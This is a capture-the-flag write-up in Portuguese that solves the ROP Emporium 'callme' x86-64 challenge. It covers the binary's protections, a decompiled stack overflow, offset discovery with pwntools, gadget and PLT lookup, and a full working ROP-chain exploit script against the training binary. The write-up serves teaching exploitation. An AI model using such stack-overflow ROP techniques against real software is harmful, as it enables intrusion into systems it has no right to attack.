# Write-up: callme (ROP Emporium) — x86-64

*Técnica: Return-Oriented Programming (ROP) via PLT, com controle de três argumentos por chamada*

## Introdução

O **callme** é um dos desafios clássicos do ROP Emporium. Seu objetivo é didático: a partir de um estouro de buffer na pilha, montar uma cadeia de retorno (ROP chain) capaz de chamar, em sequência, três funções do próprio binário — `callme_one`, `callme_two` e `callme_three` — passando para cada uma delas os mesmos três argumentos, na ordem certa.

O diferencial desse desafio em relação a um ROP simples (como o `split`) é justamente esse: não basta controlar o RIP e chamar uma função, é preciso controlar **múltiplos registradores de argumento** antes de cada chamada. É isso que torna o desafio um bom passo seguinte na curva de aprendizado de ROP.

A seguir, o raciocínio completo, passo a passo, com as ferramentas usadas em cada etapa.

## 1. Reconhecimento de proteções binárias (checksec)

Todo exploit começa entendendo quais proteções o binário possui, pois são elas que definem qual técnica é viável. Comando usado:

```
checksec --file=./callme
```

Saída:

```
RELRO           STACK CANARY      NX            PIE             RPATH      RUNPATH      Symbols         FORTIFY Fortified       Fortifiable     FILE
Partial RELRO   No canary found   NX enabled    No PIE          No RPATH   RW-RUNPATH   74 Symbols        No    0               3               ./callme
```

Duas proteções aqui guiam diretamente a estratégia:

- **NX enabled**: a pilha não é executável. Isso descarta de cara a opção de injetar um shellcode no buffer estourado e saltar para ele. É exatamente essa restrição que justifica o uso de ROP: em vez de código novo, reaproveitamos código **já existente e executável** dentro do próprio binário (as funções `callme_one/two/three` e os gadgets).
- **No PIE**: o binário não é compilado como *Position Independent Executable*, isto é, ele é sempre carregado no mesmo endereço-base, inclusive entre execuções diferentes. Na prática, isso significa que todos os endereços relevantes — PLT, gadgets — são **fixos** e podem ser escritos diretamente no exploit, sem nenhuma necessidade de vazar endereço nenhum antes.

(As demais colunas — RELRO parcial, RPATH/RUNPATH, Symbols, Fortify — não têm papel decisivo nesta exploração específica.)

## 2. Análise estática com o Ghidra

Com o binário carregado no Ghidra, a função `main` aparece assim:

```c
undefined8 main(void)

{
  setvbuf(stdout,(char *)0x0,2,0);
  puts("callme by ROP Emporium");
  puts("x86_64\n");
  pwnme();
  puts("\nExiting");
  return 0;
}
```

E a função `pwnme`, que é quem realmente interessa:

```c
void pwnme(void)

{
  undefined1 local_28 [32];
  
  memset(local_28,0,0x20);
  puts("Hope you read the instructions...\n");
  printf("> ");
  read(0,local_28,0x200);
  puts("Thank you!");
  return;
}
```

O problema salta aos olhos: `local_28` é um buffer de apenas `0x20` (32) bytes, mas o `read()` logo abaixo aceita até `0x200` (512) bytes de entrada, sem nenhuma validação de tamanho. Ou seja, é possível escrever até 512 bytes num espaço de 32 — um estouro de pilha clássico, grande o suficiente para sobrescrever o endereço de retorno da função e, a partir dele, construir uma ROP chain inteira.

## 3. Determinando o offset exato até o RIP

Antes de construir qualquer payload, é preciso saber exatamente quantos bytes de “lixo” são necessários até alcançar o endereço de retorno salvo na pilha. O script usado foi:

```python
from pwn import *

# Gera o padrão de 200 bytes
padrao = cyclic(200, n=8)  # manda 200 bytes em grupos de 8 antes de mudar a repetição

# Roda o programa e manda o padrão
p = process('./callme')
p.sendline(padrao)
p.wait()  # Espera ele travar

core = p.corefile  # salva o core dump para analisar o último estado da memória antes do crash
offset = cyclic_find(core.read(core.rsp, 8), n=8)
print(f"O offset exato é: {offset}")
```

A lógica aqui é direta: `cyclic()` gera um padrão em que cada bloco de 8 bytes é único, de forma que, ao encontrar qualquer trecho desse padrão na memória, dá para saber exatamente em que posição do buffer original ele estava. O `corefile` guarda o estado completo da memória (incluindo registradores) no exato momento do crash; `core.rsp` aponta para onde o RSP estava nesse instante, e `core.read(core.rsp, 8)` lê os 8 bytes que estavam lá. Passando esses bytes para `cyclic_find()`, descobrimos a posição exata desse trecho dentro do padrão original — ou seja, o offset.

Saída obtida:

```
[+] Starting local process './callme': pid 26297
[*] Process './callme' stopped with exit code -11 (SIGSEGV) (pid 26297)
[+] Parsing corefile...: Done
[*] '/home/kali/Downloads/core.26297'
    Arch:      amd64-64-little
    RIP:       0x4008f1
    RSP:       0x7ffffbc83a28
    Exe:       '/home/kali/Downloads/callme' (0x400000)
    Fault:     0x6161616161616166
O offset exato é: 40
```

O valor 40 faz sentido com o que vimos no Ghidra: o buffer `local_28` tem 32 bytes, e os 8 bytes seguintes correspondem ao RBP salvo na pilha (o frame anterior). Somando os dois, 32 + 8 = 40 bytes de padding são necessários antes de alcançar o endereço de retorno.

## 4. Escolhendo o gadget de ROP

O enunciado do desafio exige passar **três argumentos** para cada uma das três funções. Pela convenção de chamada do System V AMD64 ABI (usada em Linux x86-64), os três primeiros argumentos inteiros/ponteiro de uma função são passados, nessa ordem, pelos registradores `rdi`, `rsi` e `rdx`. Logo, o gadget ideal é aquele capaz de controlar os três de uma vez só, em vez de precisar de três gadgets separados.

Busca feita com ROPgadget:

```
ROPgadget --binary ./callme | grep 'pop rdi'
0x000000000040093c : pop rdi ; pop rsi ; pop rdx ; ret
0x00000000004009a3 : pop rdi ; ret
```

Entre as duas opções, a primeira (`pop rdi ; pop rsi ; pop rdx ; ret`, em `0x40093c`) é a escolhida: um único gadget que, ao ser alcançado pelo `ret`, consome da pilha três valores em sequência e os coloca exatamente nos três registradores de argumento necessários, deixando tudo pronto para a chamada da função logo em seguida.

## 5. Localizando os endereços das funções (PLT)

Com o gadget definido, falta o endereço de cada uma das três funções-alvo. A busca foi feita com objdump:

```
objdump -d ./callme | grep 'callme_.*@plt'
00000000004006f0 <callme_three@plt>:
0000000000400720 <callme_one@plt>:
0000000000400740 <callme_two@plt>:
  400905:       e8 e6 fd ff ff          call   4006f0 <callme_three@plt>
  400919:       e8 22 fe ff ff          call   400740 <callme_two@plt>
  40092d:       e8 ee fd ff ff          call   400720 <callme_one@plt>
```

### Por que usar a PLT e não a GOT diretamente?

A **GOT** (Global Offset Table) é a tabela que efetivamente guarda o endereço real de cada função em memória. O problema é que esse endereço só é conhecido (e preenchido) em tempo de execução — e, além disso, para inspecionar a GOT diretamente seria necessário rodar o binário sob um depurador (como o GDB) e ler a tabela já carregada, algo que não é prático de se fazer dentro de um exploit automatizado.

A **PLT** (Procedure Linkage Table), por sua vez, é um “atalho” fixo no próprio binário: cada entrada da PLT é um pequeno trecho de código, sempre no mesmo endereço (já que o binário não usa PIE), cuja única função é saltar indiretamente para o endereço guardado na GOT correspondente. Ou seja, chamar `callme_one@plt` tem exatamente o mesmo efeito de chamar `callme_one` diretamente, só que por um endereço que já é conhecido estaticamente, sem precisar inspecionar nada em tempo de execução.

Em forma de diagrama:

```
+---------------------------+
|  Código do programa       |
|                           |
|  call callme_one@plt      |
+-------------+-------------+
              |
              v
+---------------------------+
|  PLT (Procedure Linkage   |
|  Table) — endereço fixo   |
|                           |
|  callme_one@plt:          |
|    jmp  *GOT[callme_one]  |
+-------------+-------------+
              |
              v
+---------------------------+
|  GOT (Global Offset       |
|  Table)                   |
|                           |
|  GOT[callme_one] =        |
|  endereço real da função  |
|  callme_one em memória    |
+-------------+-------------+
              |
              v
+---------------------------+
|  Código real de           |
|  callme_one()             |
+---------------------------+
```

Resumindo: a GOT guarda o endereço real; a PLT é o caminho fixo e previsível para chegar até ele. Usar os endereços da PLT no exploit resolve o problema de não ter como (nem precisar) ler a GOT antecipadamente.

## 6. Construção do exploit

Com offset, gadget e endereços das três funções em mãos, o exploit final ficou:

```python
from pwn import *

# Configurações do binário
context.arch = 'amd64'

# Endereços das funções na PLT
callme_one = 0x400720
callme_two = 0x400740
callme_three = 0x4006f0

# Gadget para controlar os argumentos
pop_rdi_rsi_rdx_ret = 0x40093c

# Argumentos que as funções esperam
arg1 = 0xdeadbeefdeadbeef
arg2 = 0xcafebabecafebabe
arg3 = 0xd00df00dd00df00d

# Offset até o RIP
offset = 40

# Monta o payload
payload = b''

# Padding até o RIP
payload += b'A' * offset

# Chamada callme_one(arg1, arg2, arg3)
payload += p64(pop_rdi_rsi_rdx_ret)
payload += p64(arg1)
payload += p64(arg2)
payload += p64(arg3)
payload += p64(callme_one)

# Chamada callme_two(arg1, arg2, arg3)
payload += p64(pop_rdi_rsi_rdx_ret)
payload += p64(arg1)
payload += p64(arg2)
payload += p64(arg3)
payload += p64(callme_two)

# Chamada callme_three(arg1, arg2, arg3)
payload += p64(pop_rdi_rsi_rdx_ret)
payload += p64(arg1)
payload += p64(arg2)
payload += p64(arg3)
payload += p64(callme_three)

# Executa o exploit
elf = ELF('./callme')
p = elf.process()

p.recvuntil(b'>')
p.sendline(payload)

# Recebe a flag
result = p.recvall()
print(result.decode())
```

### Como a cadeia funciona, bloco a bloco

O payload é construído em quatro blocos lógicos:

1. **Padding (40 bytes de `'A'`)**: preenche o buffer e o RBP salvo até alcançar exatamente o endereço de retorno da `pwnme`.
2. **Três blocos idênticos em estrutura**, um para cada função-alvo. Cada bloco segue o padrão:
   - endereço do gadget `pop rdi ; pop rsi ; pop rdx ; ret`;
   - os três argumentos, na ordem em que serão consumidos pelo `pop` (primeiro para `rdi`, depois `rsi`, depois `rdx`);
   - o endereço da função-alvo (na PLT), para onde o `ret` do gadget desvia o fluxo assim que os três registradores já estão carregados.

Como cada função (`callme_one/two/three`) espera os três argumentos nos mesmos registradores (`rdi`, `rsi`, `rdx`), o mesmo gadget é reaproveitado três vezes seguidas — uma vez antes de cada chamada — simplesmente recarregando os registradores e redirecionando para a próxima função da cadeia.

A classe `ELF('./callme')` carrega os símbolos e metadados do binário (não é usada para resolver os endereços manuais do exploit, que já estão hardcoded, mas facilita o início do processo via `elf.process()`). O script aguarda o prompt `>` impresso por `pwnme`, envia o payload completo de uma vez com `sendline`, e por fim usa `recvall()` para capturar toda a saída restante do programa — que inclui a flag, resultado das três chamadas encadeadas sendo executadas com sucesso.

## Conclusão

O `callme` evolui diretamente a partir de um ROP simples (como o `split`, que usa apenas um `pop rdi ; ret` para uma única chamada a `system`): aqui, a exigência de três argumentos por chamada e de três chamadas encadeadas obriga a usar um gadget composto (`pop rdi ; pop rsi ; pop rdx ; ret`) e a repetir o padrão *gadget + argumentos + endereço da função* várias vezes dentro do mesmo payload.

A combinação **NX ativo + No PIE** é o que define toda a estratégia: NX impede shellcode na pilha, forçando o uso de ROP; a ausência de PIE garante que todos os endereços usados (gadget e entradas da PLT) sejam fixos e conhecíveis estaticamente, sem necessidade de vazamento de memória.
